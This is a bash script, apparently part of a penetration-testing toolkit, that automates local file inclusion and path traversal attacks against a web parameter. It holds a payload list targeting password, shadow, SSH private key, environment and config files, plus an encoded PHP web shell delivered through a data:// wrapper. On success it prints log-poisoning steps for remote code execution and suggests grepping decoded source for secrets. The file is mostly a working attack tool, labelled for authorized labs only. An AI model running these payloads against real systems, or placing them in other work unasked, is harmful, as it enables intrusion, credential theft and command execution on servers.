#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - LFI/RFI Path Traversal Tester
#
# Usage:
#   ./lfi_tester.sh <URL_WITH_PARAM> [OUTPUT_DIR]
#
# Example:
#   ./lfi_tester.sh "http://10.10.10.10/page.php?file=FUZZ" ./output/lfi
#   ./lfi_tester.sh "http://10.10.10.10/index.php?lang=FUZZ"
#
# FUZZ placeholder is replaced with each LFI payload.
# Authorized lab/assessment environments only.
# ============================================================

set -u

URL_TEMPLATE="${1:-}"
OUT="${2:-/tmp/lfi_$(date +%s)}"

if [[ -z "$URL_TEMPLATE" ]]; then
    echo "Usage: $0 <URL_WITH_FUZZ> [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/page.php?file=FUZZ' ./lfi_out"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "           LFI / PATH TRAVERSAL TESTER"
echo "============================================================"
echo -e "${NC}"
echo "Template URL : $URL_TEMPLATE"
echo "Output       : $OUT"
echo

# ─────────────────────────────────────────────
# LFI Payload List
# ─────────────────────────────────────────────

PAYLOADS=(
    # Basic Unix files
    "/etc/passwd"
    "/etc/shadow"
    "/etc/hosts"
    "/etc/hostname"
    "/etc/issue"
    "/proc/version"
    "/proc/self/environ"
    "/proc/self/cmdline"
    "/proc/self/status"
    "/root/.bash_history"
    "/root/.ssh/id_rsa"
    "/home/$(whoami 2>/dev/null || echo user)/.bash_history"

    # Path traversal variants
    "../../etc/passwd"
    "../../../etc/passwd"
    "../../../../etc/passwd"
    "../../../../../etc/passwd"
    "../../../../../../etc/passwd"
    "../../../../../../../etc/passwd"

    # URL-encoded traversal
    "..%2F..%2Fetc%2Fpasswd"
    "..%252F..%252Fetc%252Fpasswd"
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd"
    "%2e%2e/%2e%2e/etc/passwd"

    # Null byte (PHP < 5.3.4)
    "/etc/passwd%00"
    "../../etc/passwd%00"
    "/etc/passwd%00.jpg"

    # Double encoding
    "..%25%32%66..%25%32%66etc%25%32%66passwd"

    # PHP wrappers (for RCE via LFI)
    "php://filter/convert.base64-encode/resource=/etc/passwd"
    "php://filter/read=convert.base64-encode/resource=index.php"
    "php://filter/read=convert.base64-encode/resource=../config.php"
    "php://filter/read=convert.base64-encode/resource=../../config.php"
    "php://input"
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4="

    # Log poisoning (after injecting PHP into User-Agent via NC)
    "/var/log/apache2/access.log"
    "/var/log/apache/access.log"
    "/var/log/nginx/access.log"
    "/var/log/nginx/error.log"
    "/var/log/auth.log"
    "/var/log/syslog"
    "/proc/self/fd/0"
    "/proc/self/fd/1"
    "/proc/self/fd/2"

    # SSH authorized keys via LFI to write
    "/root/.ssh/authorized_keys"
    "/home/www-data/.ssh/authorized_keys"

    # Windows paths
    "C:\\Windows\\System32\\drivers\\etc\\hosts"
    "C:\\Windows\\win.ini"
    "C:\\boot.ini"
    "C:\\inetpub\\wwwroot\\web.config"
    "..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts"
    "..\\..\\..\\Windows\\win.ini"
    "..\\..\\..\\..\\..\\..\\.\\Windows\\win.ini"
    "%windir%\\win.ini"

    # Apache config
    "/etc/apache2/apache2.conf"
    "/etc/httpd/conf/httpd.conf"
    "/usr/local/apache2/conf/httpd.conf"
    "/etc/nginx/nginx.conf"
    "/etc/nginx/sites-enabled/default"

    # PHP config
    "/etc/php.ini"
    "/etc/php5/apache2/php.ini"
    "/etc/php7.0/apache2/php.ini"
    "/usr/local/lib/php.ini"
)

# ─────────────────────────────────────────────
# Scan
# ─────────────────────────────────────────────

HITS_FILE="$OUT/lfi_hits.txt"
echo "LFI HITS - $(date)" > "$HITS_FILE"
HIT_COUNT=0
TESTED=0

info "Testing ${#PAYLOADS[@]} payloads against: $URL_TEMPLATE"
echo

for PAYLOAD in "${PAYLOADS[@]}"; do
    TESTED=$((TESTED + 1))
    TARGET_URL="${URL_TEMPLATE/FUZZ/$PAYLOAD}"

    # Make request, capture response body and HTTP code
    HTTP_RESPONSE=$(curl -sk \
        --max-time 6 \
        --path-as-is \
        -w "\n###STATUS###%{http_code}" \
        "$TARGET_URL" 2>/dev/null)

    # The marker itself is made of '#' characters, so splitting on '#'
    # with cut -f4 landed on the literal word "STATUS" rather than the
    # code that follows it - which then made the "$HTTP_CODE" -eq 200
    # check below always fail, silently disabling the fallback
    # "POSSIBLE" hit detection for every payload. Use a lookbehind.
    HTTP_CODE=$(echo "$HTTP_RESPONSE" | grep -oP '###STATUS###\K[0-9]+')
    BODY=$(echo "$HTTP_RESPONSE" | grep -v "###STATUS###")
    BODY_LEN=${#BODY}

    # Detect hits: look for common file content markers
    if echo "$BODY" | grep -qiE 'root:x:|root::|daemon:|bin:/bin|nobody:x:|\\[boot loader\\]|\\[operating systems\\]|for 16-bit|WIN\.INI|extension='; then
        HIT_COUNT=$((HIT_COUNT + 1))
        hit "HIT! Payload: $PAYLOAD (HTTP $HTTP_CODE, ${BODY_LEN} bytes)"
        {
            echo "============================================================"
            echo "PAYLOAD: $PAYLOAD"
            echo "URL: $TARGET_URL"
            echo "HTTP: $HTTP_CODE  |  Size: ${BODY_LEN}"
            echo "------------------------------------------------------------"
            echo "$BODY" | head -n 20
            echo "============================================================"
        } >> "$HITS_FILE"

        # Save the full response
        SAFE_NAME=$(echo "$PAYLOAD" | sed 's|[/:\\%]|_|g')
        echo "$BODY" > "$OUT/hit_${SAFE_NAME}.txt"
    elif [[ "$HTTP_CODE" -eq 200 && "$BODY_LEN" -gt 100 ]]; then
        warn "Possible hit (HTTP 200, ${BODY_LEN} bytes): $PAYLOAD"
        {
            echo "POSSIBLE: $PAYLOAD  HTTP:$HTTP_CODE  Size:${BODY_LEN}"
            echo "$BODY" | head -n 5
            echo
        } >> "$OUT/lfi_possible.txt"
    fi

    printf "\r[*] Tested %d/%d | Hits: %d" "$TESTED" "${#PAYLOADS[@]}" "$HIT_COUNT"
done

echo
echo

# ─────────────────────────────────────────────
# PHP Filter Wrapper Decode
# ─────────────────────────────────────────────
if [[ $HIT_COUNT -gt 0 ]]; then
    ok "Found $HIT_COUNT confirmed LFI hits!"
    echo
    echo -e "${CYAN}=== PHP Base64 Filter Decode (if applicable) ===${NC}"
    echo "If you got a base64-encoded response via php://filter, decode it:"
    echo "  echo '<BASE64_STRING>' | base64 -d > decoded_source.php"
    echo "  cat decoded_source.php | grep -Ei 'password|db_pass|secret|key'"
    echo
    echo -e "${CYAN}=== Log Poisoning RCE (if /var/log/*.log is readable) ===${NC}"
    echo "  # Step 1: Inject PHP into Apache log via User-Agent:"
    echo "  curl -A '<?php system(\$_GET[\"cmd\"]); ?>' http://<TARGET>/"
    echo "  # Step 2: Execute via LFI:"
    echo "  curl '${URL_TEMPLATE/FUZZ//var/log/apache2/access.log}&cmd=id'"
fi

# Summary
{
    echo "============================================================"
    echo "LFI TESTER SUMMARY"
    echo "============================================================"
    echo "Template URL   : $URL_TEMPLATE"
    echo "Total Tested   : $TESTED"
    echo "Confirmed Hits : $HIT_COUNT"
    echo "Output Dir     : $OUT"
    echo "============================================================"
} > "$OUT/LFI_SUMMARY.txt"

cat "$OUT/LFI_SUMMARY.txt"
ok "Full results saved to: $OUT"
